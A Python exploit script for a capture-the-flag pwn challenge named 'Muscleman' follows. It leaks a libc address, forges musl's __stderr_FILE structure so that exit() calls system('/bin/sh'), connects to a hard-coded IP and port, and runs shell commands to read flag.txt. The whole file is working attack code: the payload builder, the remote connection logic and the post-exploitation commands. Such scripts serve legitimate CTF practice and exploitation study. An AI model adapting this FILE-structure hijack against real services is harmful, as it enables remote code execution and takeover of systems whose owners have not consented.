#!/usr/bin/env python3
"""Muscleman - BackdoorCTF 2026 (pwn)

Bug: main() leaks puts(), reads up to 254 bytes with fgets(buf, 0xff, stdin),
then does memcpy(stderr, buf, 0x100).  stderr is musl's __stderr_FILE object,
so the 256-byte copy overwrites a FILE struct in libc.

On exit(), musl's __stdio_exit() -> close_file(&__stderr_FILE):
    if (f->lock >= 0) __lockfile(f);
    if (f->wpos != f->wbase) f->write(f, 0, 0);
    if (f->rpos != f->rend) f->seek(f, f->rpos - f->rend, 1);

We fake the FILE as:
    offset 0x00: "/bin/sh\\0"   (flags + padding -> FILE* is the command string)
    offset 0x08: rpos = rend = 0
    offset 0x28: wpos = 1       (different from wbase to force the write call)
    offset 0x38: wbase = 0
    offset 0x48: write = system
    offset 0x8c: lock = -1      (skip __lockfile)
Then close_file() calls system("/bin/sh") for us.
"""
import re
import socket
import struct
import sys
import time

HOST = "136.71.32.116"
PORT = 6028

# offsets in the supplied musl libc.so
PUTS = 0x570CD
SYSTEM = 0x4955A
STDERR_FILE = 0xA60E0  # __stderr_FILE (the FILE object itself, not the pointer)


def p64(x: int) -> bytes:
    return struct.pack("<Q", x)


def build_payload(system: int) -> bytes:
    p = bytearray(0x98)
    p[0x00:0x08] = b"/bin/sh\x00"   # flags + padding
    p[0x08:0x10] = p64(0)           # rpos
    p[0x10:0x18] = p64(0)           # rend == rpos -> no seek call
    p[0x18:0x20] = p64(0)           # close
    p[0x20:0x28] = p64(0)           # wend
    p[0x28:0x30] = p64(1)           # wpos != wbase -> call write(f, 0, 0)
    p[0x30:0x38] = p64(0)           # mustbezero_1
    p[0x38:0x40] = p64(0)           # wbase
    p[0x40:0x48] = p64(0)           # read
    p[0x48:0x50] = p64(system)      # write = system
    p[0x50:0x58] = p64(0)           # seek
    p[0x8C:0x90] = b"\xff\xff\xff\xff"  # lock = -1 -> skip __lockfile
    return bytes(p)


def recv_until(sock: socket.socket, needle: bytes, timeout: float = 5.0) -> bytes:
    sock.settimeout(timeout)
    data = b""
    while needle not in data:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        data += chunk
    return data


def exploit(host: str = HOST, port: int = PORT):
    for attempt in range(1, 20):
        s = socket.create_connection((host, port), timeout=10)
        banner = recv_until(s, b"\n")          # "GO GO GO GO \n"
        leak_raw = recv_until(s, b"\n", 2.0)   # printf("%p", puts) - no newline
        m = re.search(rb"0x[0-9a-fA-F]+", banner + leak_raw)
        if not m:
            print(f"[-] attempt {attempt}: no leak in {banner + leak_raw!r}")
            s.close()
            continue

        leak = int(m.group(0), 16)
        base = leak - PUTS
        system = base + SYSTEM
        stderr_file = base + STDERR_FILE
        payload = build_payload(system)

        # fgets stops at '\n'; reconnect until the address bytes contain none.
        if b"\n" in payload:
            print(f"[-] attempt {attempt}: newline in payload, retrying")
            s.close()
            continue

        print(f"[*] target         : {host}:{port}")
        print(f"[*] puts leak      : {leak:#x}")
        print(f"[*] libc base      : {base:#x}")
        print(f"[*] system         : {system:#x}")
        print(f"[*] __stderr_FILE  : {stderr_file:#x}")
        print(f"[*] payload        : {len(payload)} bytes, lock={payload[0x8c:0x90].hex()}, write={struct.unpack_from('<Q', payload, 0x48)[0]:#x}")

        s.sendall(payload + b"\n")
        time.sleep(0.3)
        s.sendall(b"echo __PWNED__; id; pwd; ls -la; cat flag.txt; echo __END__; exit\n")
        out = recv_until(s, b"__END__", 5.0)
        s.close()

        text = out.decode("latin1", errors="replace")
        print("[*] shell output:")
        print(text.rstrip())
        fm = re.search(r"flag\{[^}\r\n]+\}", text)
        if fm:
            print(f"[+] flag: {fm.group(0)}")
            return fm.group(0)
        print("[-] no flag in output, retrying")
    raise SystemExit("exploit failed")


if __name__ == "__main__":
    flag = exploit()
    sys.exit(0)
